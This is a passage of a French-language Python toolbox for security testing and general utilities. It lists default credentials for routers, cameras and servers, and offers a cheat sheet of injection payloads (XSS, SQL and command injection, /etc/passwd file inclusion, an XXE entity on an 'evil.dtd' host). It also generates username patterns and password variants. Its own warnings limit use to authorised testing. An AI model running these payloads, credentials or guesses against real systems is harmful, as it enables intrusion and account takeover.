    patterns = [p + "." + n, p + "_" + n, p + n, n + "." + p, n + p, p[0] + n, p + n[0],
                p[0] + "." + n, n + "." + p[0], p + "-" + n, n, p]
    uniq = list(dict.fromkeys(patterns))
    out = say("ok", f"{len(uniq)} identifiant(s) genere(s)") + "\n" + kv([("►", u) for u in uniq])
    if domaine:
        dm = dom(domaine)
        if dm:
            out += "\n" + say("info", f"Adresses e-mail possibles sur {dm}") + "\n"
            out += kv([("►", f"{u}@{dm}") for u in uniq[:8]])
    out += "\n" + say("info", "OSINT classique pour cartographier les identifiants humains avant un test de phishing autorise ou un audit de mots de passe.")
    return out


DEFAULT_CREDS = [
    ("Netgear (anciens modeles)", "admin", "password"), ("Netgear (modeles recents)", "admin", "defini via app/etiquette"),
    ("D-Link", "admin", "(vide)"), ("TP-Link", "admin", "admin"), ("Linksys", "admin", "admin"),
    ("Belkin", "admin", "(vide)"), ("Asus routeurs", "admin", "admin"), ("Zyxel routeur", "admin", "1234"),
    ("Technicolor / Thomson", "admin", "admin"), ("Sagemcom (box operateur)", "admin", "admin"),
    ("MikroTik RouterOS", "admin", "(vide)"), ("Cisco (anciens routeurs)", "cisco", "cisco"),
    ("Ubiquiti UniFi (ancien firmware)", "ubnt", "ubnt"), ("Ubiquiti EdgeRouter", "ubnt", "ubnt"),
    ("pfSense", "admin", "pfsense"), ("SonicWall", "admin", "password"),
    ("Fortinet FortiGate (1er demarrage)", "admin", "(vide)"),
    ("Hikvision cameras", "admin", "12345"), ("Dahua cameras", "admin", "admin"),
    ("Axis cameras", "root", "pass"), ("Foscam cameras", "admin", "(vide)"), ("Reolink cameras", "admin", "(vide)"),
    ("Avtech DVR/NVR", "admin", "admin"),
    ("Synology NAS", "admin", "(vide)"), ("QNAP NAS", "admin", "admin"),
    ("Western Digital My Cloud", "admin", "(vide)"), ("Buffalo NAS", "admin", "password"),
    ("Raspberry Pi OS", "pi", "raspberry"), ("Vagrant box standard", "vagrant", "vagrant"),
    ("MySQL (install par defaut)", "root", "(vide)"), ("PostgreSQL (images Docker)", "postgres", "postgres"),
    ("MongoDB (bind 0.0.0.0 sans auth)", "(aucune auth par defaut)", "-"),
    ("Redis (sans mot de passe)", "(aucune auth par defaut)", "-"),
    ("Elasticsearch (sans securite activee)", "(aucune auth par defaut)", "-"),
    ("phpMyAdmin (certaines distros)", "root", "(vide)"), ("Tomcat Manager", "tomcat", "tomcat"),
    ("Jenkins (1er demarrage)", "admin", "cle auto-generee"), ("Grafana", "admin", "admin"),
    ("Zabbix", "Admin", "zabbix"), ("Nagios XI", "nagiosadmin", "nagiosadmin"),
    ("Kibana/Elastic (demo)", "elastic", "changeme"), ("Portainer", "admin", "defini au 1er lancement"),
    ("MinIO", "minioadmin", "minioadmin"), ("RabbitMQ", "guest", "guest (acces local uniquement par defaut)"),
    ("VMware ESXi", "root", "defini a l'install"), ("Dell iDRAC", "root", "calvin"),
    ("HP iLO", "Administrator", "genere, imprime sur l'etiquette"), ("Supermicro IPMI", "ADMIN", "ADMIN"),
    ("APC UPS/PDU", "apc", "apc"),
    ("Metasploitable2 (VM d'entrainement)", "msfadmin", "msfadmin"),
    ("DVWA (VM d'entrainement)", "admin", "password"),
]


def tool_default_creds(v):
    k = v.strip().lower()
    rows = [r for r in DEFAULT_CREDS if k in r[0].lower()] if k else DEFAULT_CREDS
    if not rows:
        return say("warn", f"Rien trouve pour « {v} ». Essaie un nom de marque ou de service.")
    out = kv([(name, f"{user} / {pwd}") for name, user, pwd in rows])
    out += "\n" + say("warn", "Ces identifiants sont documentes publiquement dans les manuels : verifie et change-les systematiquement sur tes propres equipements.")
    return out


PAYLOADS = {
    "xss": ["<script>alert(1)</script>", '"><img src=x onerror=alert(1)>', "'><svg onload=alert(1)>",
            "javascript:alert(1)", "<img src=x onerror=alert(document.domain)>", "<body onload=alert(1)>",
            "'-alert(1)-'", "<iframe src=javascript:alert(1)>"],
    "sqli": ["' OR '1'='1", "' OR 1=1--", "admin'--", "' UNION SELECT NULL--", "1' AND SLEEP(5)--",
             "' OR 'a'='a", "1 OR 1=1", "') OR ('1'='1"],
    "cmdi": ["; id", "| whoami", "`id`", "$(whoami)", "&& id", "|| id", "; ping -c 1 127.0.0.1"],
    "lfi": ["../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd",
            "php://filter/convert.base64-encode/resource=index.php", "....//....//....//etc/passwd",
            "/etc/passwd%00", "..\\..\\..\\windows\\win.ini"],
    "ssti": ["{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "{{config}}", "${{7*7}}"],
    "xxe": ['<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
            '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://example.com/evil.dtd">%xxe;]>'],
    "nosqli": ['{"$gt":""}', "admin' || '1'=='1", '{"$ne": null}', "' || 1==1"],
}
PAYLOAD_ALIAS = {"sql": "sqli", "cmd": "cmdi", "command": "cmdi", "xml": "xxe", "nosql": "nosqli"}


def tool_payload_cheatsheet(v):
    k = re.sub(r"[^a-z]", "", v.strip().lower())
    k = k if k in PAYLOADS else PAYLOAD_ALIAS.get(k, k)
    if k not in PAYLOADS:
        return (say("info", "Categories : " + ", ".join(c.upper() for c in PAYLOADS)) + "\n"
                + say("warn", "Tape une categorie ci-dessus pour afficher les charges utiles de base."))
    out = say("warn", "⚠ Uniquement sur des systemes que tu es explicitement autorise a tester.") + "\n"
    out += kv([(f"#{i+1}", p) for i, p in enumerate(PAYLOADS[k])])
    out += "\n" + say("info", "Payloads pedagogiques de base : une cible reelle filtree demande generalement un contournement specifique.")
    return out


USER_AGENTS = {
    "desktop": [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/128.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:130.0) Gecko/20100101 Firefox/130.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.5 Safari/605.1.15",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Edg/128.0.0.0",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/128.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 OPR/114.0.0.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7; rv:130.0) Gecko/20100101 Firefox/130.0",
    ],
    "mobile": [
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 Chrome/128.0 Mobile Safari/537.36",
        "Mozilla/5.0 (iPad; CPU OS 17_5 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 Chrome/128.0 Mobile Safari/537.36",
    ],
    "bot": [
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
        "Mozilla/5.0 (compatible; Applebot/0.1; +http://www.apple.com/go/applebot)",
        "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)",
        "curl/8.7.1", "python-requests/2.32.0", "Wget/1.24.5", "PostmanRuntime/7.42.0",
    ],
}


def tool_user_agent_generator(v):
    k = v.strip().lower()
    cats = [k] if k in USER_AGENTS else list(USER_AGENTS)
    rows = [(c, ua) for c in cats for ua in USER_AGENTS[c]]
    return kv(rows) + "\n" + say("info", "Utile pour tester le rendu ou la detection de bots d'un site qui t'appartient.")


PENTEST_CHECKLISTS = {
    "web": ["Cartographie (pages, formulaires, parametres)", "Fingerprint techno (headers, erreurs, cookies)",
            "Gestion des sessions et des droits (IDOR, elevation)", "Validation des entrees (XSS, injections)",
            "Authentification (mots de passe, 2FA, verrouillage)", "Configuration serveur (en-tetes, TLS, CORS)",
            "Logique metier (contournement de parcours)", "Rapport : preuve, impact, remediation"],
    "api": ["Decouverte des endpoints (doc, Swagger, JS)", "Authentification et jetons (expiration, scope)",
            "Controle d'acces par objet (IDOR / BOLA)", "Limitation de debit (rate limiting)",
            "Validation et injection cote serveur", "Exposition de donnees sensibles",
            "Versions obsoletes exposees en parallele"],
    "reseau": ["Decouverte d'hotes actifs", "Scan de ports et services", "Identification des versions (bannieres)",
               "Recherche de vulnerabilites connues (CVE)", "Services mal configures (partages, anonyme)",
               "Segmentation reseau et VLAN", "Journalisation et detection (IDS/IPS)"],
    "wifi": ["Identification des reseaux et chiffrement (WPA2/3)", "Points d'acces non autorises (rogue AP)",
             "Robustesse de la phrase de passe", "Isolation du reseau invite", "Portail captif (contournement, fuite)"],
    "mobile": ["Stockage local (donnees sensibles en clair)", "Communications (certificate pinning, TLS)",
               "Permissions excessives de l'application", "Analyse du binaire (secrets codes en dur)",
               "Logique metier cote client vs serveur"],
    "cloud": ["Permissions IAM (principe du moindre privilege)", "Stockage expose publiquement (buckets)",
              "Securite reseau (groupes de securite, VPC)", "Secrets en clair (variables, images)",
              "Journalisation et alerting (CloudTrail…)"],
    "phishing": ["Scenario et pretexte credibles", "Domaine et infrastructure d'envoi",
                 "Modele d'e-mail et page de collecte", "Mesure du taux de clic / signalement",
                 "Debriefing et sensibilisation des utilisateurs"],
    "iot": ["Identifiants par defaut et mise a jour firmware", "Services reseau exposes (telnet, UPnP, debug)",
            "Chiffrement des communications (TLS, cert pinning)", "Securite de l'appli mobile associee",
            "Stockage local des secrets (cles, tokens)", "Isolation du reseau domestique/industriel"],
}
PENTEST_ALIAS = {"network": "reseau", "social": "phishing", "iot": "iot"}


def tool_pentest_methodology(v):
    k = v.strip().lower()
    k = k if k in PENTEST_CHECKLISTS else PENTEST_ALIAS.get(k, "web")
    rows = [(f"Etape {i+1}", s) for i, s in enumerate(PENTEST_CHECKLISTS[k])]
    return say("info", f"Checklist : {k.upper()}") + "\n" + kv(rows)


def tool_port_reference(v):
    k = v.strip().lower()
    if k.isdigit():
        p = int(k)
        svc = PORT_SERVICES.get(p)
        if not svc:
            return say("warn", f"Port {p} non repertorie ici (peut etre une plage ephemere ou un service applicatif custom).")
        return kv([(str(p), svc)])
    rows = [(str(p), s) for p, s in sorted(PORT_SERVICES.items()) if not k or k in s.lower()]
    if not rows:
        return say("warn", f"Rien trouve pour « {v} ». Essaie un numero de port ou un nom de service (ssh, http, smb…).")
    return say("info", f"{len(rows)} entree(s)") + "\n" + kv(rows)


LEET_MAP = {"a": "4", "e": "3", "i": "1", "o": "0", "s": "5", "t": "7"}


def _leet(word):
    return "".join(LEET_MAP.get(c.lower(), c) for c in word)


def tool_credential_mangler(v):
    base = v.strip()
    if not base or not re.match(r"^[A-Za-z0-9]+$", base):
        return say("bad", "Saisis un mot simple (prenom, nom d'entreprise…), sans espace ni symbole.")
    year = str(datetime.now().year)
    suffixes = ["", "1", "12", "123", "1234", "!", "@", "#", "01", year, year[-2:], "2024", "2025"]
    bases = list(dict.fromkeys([base.lower(), base.capitalize(), base.upper(), _leet(base.lower())]))
    seen, out_list = set(), []
    for b in bases:
        for suf in suffixes:
            cand = b + suf
            if cand not in seen:
                seen.add(cand)
                out_list.append(cand)
    out_list = out_list[:40]
    rows = [("►", c) for c in out_list]
    out = say("info", f"{len(out_list)} variante(s) generees a partir de « {base} »") + "\n" + kv(rows)
    out += "\n" + say("warn", "C'est exactement ce que testent en premier les outils de brute-force cible (Hashcat, CUPP…). "
                               "Un mot de passe base sur un nom connu + suffixe previsible tombe en quelques secondes : "
                               "prefere une phrase de passe sans lien avec toi (voir Passphrase Generator).")
    return out


# ═══════════════════════ PAGE 5 — UTILITAIRES · NOUVEAU (v2) ═══════════════════════

MORSE_MAP = {
    "A": ".-", "B": "-...", "C": "-.-.", "D": "-..", "E": ".", "F": "..-.",
    "G": "--.", "H": "....", "I": "..", "J": ".---", "K": "-.-", "L": ".-..",
    "M": "--", "N": "-.", "O": "---", "P": ".--.", "Q": "--.-", "R": ".-.",
    "S": "...", "T": "-", "U": "..-", "V": "...-", "W": ".--", "X": "-..-",
    "Y": "-.--", "Z": "--..", "0": "-----", "1": ".----", "2": "..---",
    "3": "...--", "4": "....-", "5": ".....", "6": "-....", "7": "--...",
    "8": "---..", "9": "----.", ".": ".-.-.-", ",": "--..--", "?": "..--..",
    "'": ".----.", "!": "-.-.--", "/": "-..-.", "(": "-.--.", ")": "-.--.-",
    "&": ".-...", ":": "---...", ";": "-.-.-.", "=": "-...-", "+": ".-.-.",
    "-": "-....-", "_": "..--.-", '"': ".-..-.", "$": "...-..-", "@": ".--.-.",
    " ": "/",
}
MORSE_REV = {v: k for k, v in MORSE_MAP.items()}


def tool_morse_code(v):
    s = v.strip()
    if re.fullmatch(r"[.\-/ ]+", s) and s:
        words = s.split(" / ") if " / " in s else [s]
        decoded_words = []
        for w in words:
            letters = [MORSE_REV.get(code, "¿?") for code in w.strip().split(" ") if code]
            decoded_words.append("".join(letters))
        decoded = " ".join(decoded_words)
        return kv([("Sens detecte", "Morse → texte"), ("Texte", decoded)])
    encoded = " ".join(MORSE_MAP.get(ch.upper(), "¿?") for ch in s)
    return kv([("Sens detecte", "Texte → Morse"), ("Morse", encoded)])


def tool_luhn_checker(v):
    digits = re.sub(r"[^0-9]", "", v)
    if not digits:
        return say("bad", "Saisis une suite de chiffres (numero de carte, IMEI, SIRET…).")

    def luhn_ok(num):
        total = 0
        for i, d in enumerate(reversed(num)):
            n = int(d)
            if i % 2 == 1:
                n *= 2
                if n > 9:
                    n -= 9
            total += n
        return total % 10 == 0

    valid = luhn_ok(digits)
    check_digit = None
    if len(digits) >= 1:
        base = digits[:-1]
        for cand in range(10):
            if luhn_ok(base + str(cand)):
                check_digit = cand
                break
    rows = [
        ("Nombre analyse", digits),
        ("Longueur", f"{len(digits)} chiffre(s)"),
        ("Checksum Luhn", say("ok", "valide") if valid else say("bad", "invalide")),
    ]
    if check_digit is not None:
        rows.append(("Cle de controle attendue", str(check_digit)))
    out = kv(rows)
    out += "\n" + say("info", "L'algorithme de Luhn verifie seulement la structure (anti-coquille), "
                               "jamais si le numero existe reellement ou est autorise.")
    return out


def tool_chmod_calculator(v):
    s = v.strip()
    sym_re = re.compile(r"^[r\-][w\-][x\-][r\-][w\-][x\-][r\-][w\-][x\-]$")
    if re.match(r"^[0-7]{3,4}$", s):
        s4 = s.zfill(4)
        special, owner, group, other = s4[0], s4[1], s4[2], s4[3]

        def sym(n, lead=""):
            n = int(n)
            return (lead if lead else "") + ("r" if n & 4 else "-") + ("w" if n & 2 else "-") + ("x" if n & 1 else "-")

        symbolic = sym(owner) + sym(group) + sym(other)
        sp = int(special)
        tags = []
        if sp & 4:
            tags.append("setuid")
        if sp & 2:
            tags.append("setgid")
        if sp & 1:
            tags.append("sticky bit")
        return kv([
            ("Octal saisi", s),
            ("Symbolique", symbolic),
            ("Proprietaire", sym(owner) + f"  ({owner})"),
            ("Groupe", sym(group) + f"  ({group})"),
            ("Autres", sym(other) + f"  ({other})"),
            ("Bits speciaux", ", ".join(tags) if tags else "aucun"),
        ])
    if sym_re.match(s):
        def to_oct(triplet):
            n = 0
            if triplet[0] == "r":
                n += 4
            if triplet[1] == "w":
                n += 2
            if triplet[2] == "x":
                n += 1
            return n

        owner, group, other = s[0:3], s[3:6], s[6:9]
        octal = f"{to_oct(owner)}{to_oct(group)}{to_oct(other)}"
        return kv([
            ("Symbolique saisi", s),
            ("Octal", octal),
            ("Proprietaire", f"{owner}  ({to_oct(owner)})"),
            ("Groupe", f"{group}  ({to_oct(group)})"),
            ("Autres", f"{other}  ({to_oct(other)})"),
        ])
    return say("bad", "Format attendu : octal (ex. 755, 0640) ou symbolique 9 caracteres (ex. rwxr-xr--).")


def tool_color_converter(v):
    s = v.strip()
    r = g = b = None
    if re.match(r"^#?[0-9a-fA-F]{6}$", s):
        s2 = s.lstrip("#")
        r, g, b = (int(s2[i:i + 2], 16) for i in (0, 2, 4))
    elif re.match(r"^#?[0-9a-fA-F]{3}$", s):
        s2 = s.lstrip("#")
        r, g, b = (int(c * 2, 16) for c in s2)
    else:
        m = re.match(r"^\(?\s*(\d{1,3})\s*,\s*(\d{1,3})\s*,\s*(\d{1,3})\s*\)?$", s)
        if m:
            r, g, b = (int(x) for x in m.groups())
    if r is None or not all(0 <= x <= 255 for x in (r, g, b)):
        return say("bad", "Formats acceptes : #RRGGBB, #RGB, ou r,g,b (ex. 255,105,180).")
    hexv = f"#{r:02X}{g:02X}{b:02X}"
    h, l, sat = colorsys.rgb_to_hls(r / 255, g / 255, b / 255)
    hsl = f"hsl({round(h * 360)}, {round(sat * 100)}%, {round(l * 100)}%)"
    luminance = 0.2126 * r + 0.7152 * g + 0.0722 * b
    contraste = "texte noir recommande" if luminance > 140 else "texte blanc recommande"
    swatch = f"\033[48;2;{r};{g};{b}m      {RESET}"
    return kv([
        ("Apercu", swatch),
        ("HEX", hexv),
        ("RGB", f"rgb({r}, {g}, {b})"),
        ("HSL", hsl),
        ("Luminance relative", f"{luminance:.1f} / 255 · {contraste}"),
    ])


def tool_regex_tester(v):
    if "##" not in v:
        return say("bad", "Format : motif ## texte a tester   (ex. ^[\\w.+-]+@[\\w-]+\\.[a-z]{2,}$ ## test@mail.com)")
    pattern, text = v.split("##", 1)
    pattern, text = pattern.strip(), text.strip("\n")
    try:
        rx = re.compile(pattern)
    except re.error as e:
        return say("bad", f"Motif invalide : {e}")
    matches = list(rx.finditer(text))
    rows = [("Motif", pattern), ("Texte", fit(text, 60)), ("Correspondances", str(len(matches)))]
    for i, m in enumerate(matches[:10], start=1):
        groups = f"  groupes={m.groups()}" if m.groups() else ""
        rows.append((f"  #{i}", f"« {m.group(0)} » @ {m.start()}-{m.end()}{groups}"))
    if len(matches) > 10:
        rows.append(("…", f"{len(matches) - 10} resultat(s) supplementaire(s) non affiches"))
    return kv(rows)


def tool_ipv6_tool(v):
    s = v.strip()
    try:
        addr = ipaddress.IPv6Address(s)
    except ValueError:
        return say("bad", "Adresse IPv6 invalide. Exemple : 2001:0db8:0000:0000:0000:ff00:0042:8329")
    return kv([
        ("Saisie", s),
        ("Compressee", str(addr.compressed)),
        ("Etendue (complete)", str(addr.exploded)),
        ("Type", "lien-local" if addr.is_link_local else "loopback" if addr.is_loopback
                  else "privee/ULA" if addr.is_private else "multicast" if addr.is_multicast else "globale"),
        ("Version mappee IPv4", str(addr.ipv4_mapped) if addr.ipv4_mapped else "aucune"),
        ("Entier (128 bits)", str(int(addr))),
    ])


def tool_string_case_converter(v):
    s = v.strip()
    if not s:
        return say("bad", "Saisis un texte (ex. Hello World, ou un-identifiant-existant).")
    words = [w for w in re.split(r"[\s_\-]+|(?<=[a-z0-9])(?=[A-Z])", s) if w]
    words_l = [w.lower() for w in words]
    snake = "_".join(words_l)
    kebab = "-".join(words_l)
    camel = words_l[0] + "".join(w.capitalize() for w in words_l[1:]) if words_l else ""
    pascal = "".join(w.capitalize() for w in words_l)
    constant = "_".join(w.upper() for w in words_l)
    title = " ".join(w.capitalize() for w in words_l)
    slug = kebab
    return kv([
        ("Original", s),
        ("snake_case", snake),
        ("kebab-case", kebab),
        ("camelCase", camel),
        ("PascalCase", pascal),
        ("CONSTANT_CASE", constant),
        ("Title Case", title),
        ("slug (URL)", slug),
    ])


def tool_mac_generator(v):
    s = v.strip().lower()
    vendors = {
        "vmware": "00:0c:29", "virtualbox": "08:00:27", "docker": "02:42:ac",
        "apple": "a8:5c:2c", "cisco": "00:1a:2f", "raspberry": "b8:27:eb",
    }
    oui = vendors.get(s)
    out_list = []
    for _ in range(6):
        if oui:
            suffix = ":".join(f"{secrets.randbelow(256):02x}" for _ in range(3))
            mac = f"{oui}:{suffix}"
        else:
            first = secrets.randbelow(256) & 0b11111100 | 0b00000010  # bit "localement administre", unicast
            rest = [secrets.randbelow(256) for _ in range(5)]
            mac = ":".join(f"{b:02x}" for b in [first] + rest)
        out_list.append(mac.upper())
    rows = [("►", m) for m in out_list]
    out = say("info", f"Vendeur : {s}" if oui else "Adresses aleatoires (bit local), aucun vendeur reconnu") + "\n" + kv(rows)
    out += "\n" + say("info", f"Vendeurs reconnus : {', '.join(vendors)}. Laisse vide ou saisis un mot inconnu pour du purement aleatoire.")
    return out


def tool_json_formatter(v):
    s = v.strip()
    if not s:
        return say("bad", "Colle un JSON (objet, tableau...) a valider et reformater.")
    try:
        data = json.loads(s)
    except json.JSONDecodeError as e:
        return say("bad", f"JSON invalide : {e.msg} (ligne {e.lineno}, colonne {e.colno})")
    pretty = json.dumps(data, indent=2, ensure_ascii=False, sort_keys=False)
    minified = json.dumps(data, separators=(",", ":"), ensure_ascii=False)

    def count(o):
        if isinstance(o, dict):
            return 1 + sum(count(x) for x in o.values())
        if isinstance(o, list):
            return 1 + sum(count(x) for x in o)
        return 1

    kind = "objet" if isinstance(data, dict) else "tableau" if isinstance(data, list) else type(data).__name__
    out = say("ok", f"JSON valide · type racine : {kind} · {count(data)} noeud(s)") + "\n\n"
    out += f"{DIM}— formate —{RESET}\n" + textwrap.indent(pretty, "  ") + "\n\n"
    out += f"{DIM}— minifie ({len(minified)} octets) —{RESET}\n  " + fit(minified, 90)
    return out


# ───────────────────────── Page 6 · nouveaux utilitaires (v3) ─────────────────────────

def tool_uuid_token(v):
    """Genere UUID v4, ULID (horodatee) et jetons aleatoires surs (CSPRNG)."""
    import uuid
    n = 1
    s = v.strip()
    if s and s.isdigit():
        n = max(1, min(20, int(s)))
    rows = []
    for _ in range(n):
        rows.append(("UUID v4", str(uuid.uuid4())))
    # ULID : 48 bits de temps (ms) + 80 bits d'aleatoire, encode en Crockford base32
    crock = "0123456789ABCDEFGHJKMNPQRSTVWXYZ"
    val = (int(time.time() * 1000) << 80) | secrets.randbits(80)
    ulid = ""
    for i in range(26):
        ulid = crock[(val >> (5 * i)) & 31] + ulid
    rows.append(("ULID", ulid))
    rows.append(("Hex (16 o.)", secrets.token_hex(16)))
    rows.append(("URL-safe (24 o.)", secrets.token_urlsafe(24)))
    rows.append(("Numerique (PIN 6)", f"{secrets.randbelow(1000000):06d}"))
    out = say("ok", f"{n} UUID v4 + jetons generes (generateur cryptographique)") + "\n" + kv(rows)
    out += "\n" + say("info", "Astuce : saisis un nombre (1-20) pour generer plusieurs UUID d'un coup.")
    return out


def tool_hexdump(v):
    """Dump hexadecimal facon `hexdump -C` du texte saisi (UTF-8), et l'inverse."""
    s = v
    if not s:
        return say("bad", "Saisis du texte a convertir en dump hexadecimal.")
    # Detection : si l'entree ressemble a du hex pur, on decode vers du texte.
    compact = re.sub(r"[\s:]", "", s)
    if len(compact) >= 2 and len(compact) % 2 == 0 and re.fullmatch(r"[0-9a-fA-F]+", compact):
        try:
            raw = bytes.fromhex(compact)
            txt = raw.decode("utf-8", errors="replace")
            return (say("ok", "Entree hexadecimale detectee → decodage") + "\n"
                    + kv([("Octets", len(raw)), ("Texte", fit(txt, 70))]))
        except ValueError:
            pass
    data = s.encode("utf-8")
    lines = []
    for off in range(0, len(data), 16):
        chunk = data[off:off + 16]
        hexa = " ".join(f"{b:02x}" for b in chunk)
        hexa = f"{hexa[:23]:<23}  {hexa[23:]:<24}" if len(chunk) > 8 else f"{hexa:<47}"
        asci = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        lines.append(f"  {LIGHT}{off:08x}{RESET}  {MID}{hexa}{RESET}  {DIM}|{asci}|{RESET}")
        if off >= 16 * 24:
            lines.append(f"  {DIM}… ({len(data) - off} octets supplementaires non affiches){RESET}")
            break
    head = say("ok", f"{len(data)} octet(s) · {len(s)} caractere(s)")
    return head + "\n\n" + "\n".join(lines)


def tool_text_entropy(v):
    """Entropie de Shannon + frequence des caracteres d'un texte."""
    s = v
    if not s:
        return say("bad", "Saisis un texte pour mesurer son entropie et sa composition.")
    from collections import Counter
    counts = Counter(s)
    n = len(s)
    ent = -sum((c / n) * math.log2(c / n) for c in counts.values())
    classes = {
        "minuscules": sum(1 for c in s if c.islower()),
        "majuscules": sum(1 for c in s if c.isupper()),
        "chiffres": sum(1 for c in s if c.isdigit()),
        "espaces": sum(1 for c in s if c.isspace()),
        "symboles": sum(1 for c in s if not c.isalnum() and not c.isspace()),
    }
    rows = [("Longueur", f"{n} caractere(s)"), ("Caracteres uniques", len(counts)),
            ("Entropie", f"{ent:.3f} bits/caractere"),
            ("Entropie totale", f"{ent * n:.1f} bits")]
    for k, val in classes.items():
        if val:
            rows.append((f"  {k}", f"{val} ({val * 100 // n}%)"))
    top = counts.most_common(8)
    freq = "  ".join(f"{repr(ch)}×{c}" for ch, c in top)
    out = say("ok", "Analyse statistique du texte") + "\n" + kv(rows)
    out += "\n" + say("info", f"Plus frequents : {freq}")
    return out


def tool_unicode_inspector(v):
    """Detaille chaque caractere : codepoint, hex, categorie, nom Unicode."""
    import unicodedata
    s = v
    if not s:
        return say("bad", "Saisis un ou plusieurs caracteres a inspecter.")
    rows = []
    for ch in s[:24]:
        try:
            name = unicodedata.name(ch)
        except ValueError:
            name = "(sans nom)"
        cat = unicodedata.category(ch)
        disp = ch if ch.isprintable() else "·"
        rows.append((f"{disp}  U+{ord(ch):04X}", f"dec {ord(ch)} · {cat} · {fit(name, 42)}"))
    out = say("ok", f"{len(s)} caractere(s)" + (" (24 premiers affiches)" if len(s) > 24 else "")) + "\n"
    out += kv(rows)
    utf8 = s.encode("utf-8")
    out += "\n" + say("info", f"UTF-8 : {len(utf8)} octets · {' '.join(f'{b:02x}' for b in utf8[:24])}"
                      + (" …" if len(utf8) > 24 else ""))
    return out


def tool_datasize(v):
    """Convertit une taille de donnees entre octets, Kio/Mio/Gio et Ko/Mo/Go."""
    s = v.strip().lower().replace(",", ".")
    m = re.match(r"^([0-9]*\.?[0-9]+)\s*([a-z]*)$", s)
    if not m:
        return say("bad", "Format : <nombre><unite>  (ex. 1536 Mio, 2.5 go, 1000000 o, 8 mbit)")
    num = float(m.group(1))
    unit = m.group(2) or "o"
    mult = {
        "o": 1, "octet": 1, "octets": 1, "b": 1, "byte": 1, "bytes": 1,
        "kio": 1024, "kib": 1024, "mio": 1024**2, "mib": 1024**2,
        "gio": 1024**3, "gib": 1024**3, "tio": 1024**4, "tib": 1024**4,
        "ko": 1000, "kb": 1000, "mo": 1000**2, "mb": 1000**2,
        "go": 1000**3, "gb": 1000**3, "to": 1000**4, "tb": 1000**4,
        "bit": 1 / 8, "bits": 1 / 8, "kbit": 1000 / 8, "mbit": 1000**2 / 8, "gbit": 1000**3 / 8,
    }
    if unit not in mult:
        return say("bad", f"Unite inconnue : « {unit} ». Essaie o, Kio, Mio, Gio, Ko, Mo, Go, bit, Mbit…")
    octets = num * mult[unit]
    rows = [("Octets", f"{octets:,.0f}".replace(",", " ")), ("Bits", f"{octets * 8:,.0f}".replace(",", " "))]
    rows.append(("— binaire (1024) —", ""))
    for lbl, d in (("Kio", 1024), ("Mio", 1024**2), ("Gio", 1024**3), ("Tio", 1024**4)):
        rows.append((lbl, f"{octets / d:,.4f}".rstrip("0").rstrip(".")))
    rows.append(("— decimal (1000) —", ""))
    for lbl, d in (("Ko", 1000), ("Mo", 1000**2), ("Go", 1000**3), ("To", 1000**4)):
        rows.append((lbl, f"{octets / d:,.4f}".rstrip("0").rstrip(".")))
    return say("ok", f"{num:g} {unit} = {octets:,.0f} octets".replace(",", " ")) + "\n" + kv(rows)


_LOREM = ("lorem ipsum dolor sit amet consectetur adipiscing elit sed do eiusmod tempor "
          "incididunt ut labore et dolore magna aliqua ut enim ad minim veniam quis nostrud "
          "exercitation ullamco laboris nisi aliquip ex ea commodo consequat duis aute irure "
          "dolor reprehenderit voluptate velit esse cillum dolore eu fugiat nulla pariatur").split()


def tool_testdata(v):
    """Genere des donnees de test : lorem ipsum, e-mails, IP, faux noms, etc."""
    s = (v.strip() or "lorem").lower()
    n = 3
    parts = s.split()
    kind = parts[0]
    if len(parts) > 1 and parts[1].isdigit():
        n = max(1, min(15, int(parts[1])))
    out_lines = []
    if kind.startswith("lor") or kind.startswith("text"):
        for _ in range(n):
            k = random.randint(8, 18)
            sent = " ".join(random.choice(_LOREM) for _ in range(k)).capitalize() + "."
            out_lines.append(sent)
    elif kind.startswith("mail") or kind.startswith("email"):
        doms = ["example.com", "test.fr", "demo.org", "mail.net"]
        for _ in range(n):
            u = random.choice(_LOREM) + random.choice([".", "_", ""]) + random.choice(_LOREM)
            out_lines.append(f"{u}{random.randint(1, 99)}@{random.choice(doms)}")
    elif kind.startswith("ip"):
        for _ in range(n):
            out_lines.append(".".join(str(random.randint(1, 254)) for _ in range(4)))
    elif kind.startswith("nom") or kind.startswith("name"):
        prenoms = ["Camille", "Alex", "Lou", "Noa", "Sam", "Jordan", "Eden", "Charlie"]
        noms = ["Martin", "Bernard", "Petit", "Durand", "Leroy", "Moreau", "Simon", "Laurent"]
        for _ in range(n):
            out_lines.append(f"{random.choice(prenoms)} {random.choice(noms)}")
    elif kind.startswith("tel") or kind.startswith("phone"):
        for _ in range(n):
            out_lines.append("0" + str(random.randint(6, 7)) + " " + " ".join(
                f"{random.randint(0, 99):02d}" for _ in range(4)))
    else:
        return say("bad", "Types : lorem · mail · ip · nom · tel   (ex. « mail 5 »)")
    head = say("ok", f"{len(out_lines)} ligne(s) de test · type « {kind} »")
    body = "\n".join(f"  {MID}{ln}{RESET}" for ln in out_lines)
    return head + "\n\n" + body + "\n\n" + say("info",
        "Donnees fictives, pour remplir un formulaire ou un jeu d'essai. Types : lorem, mail, ip, nom, tel.")


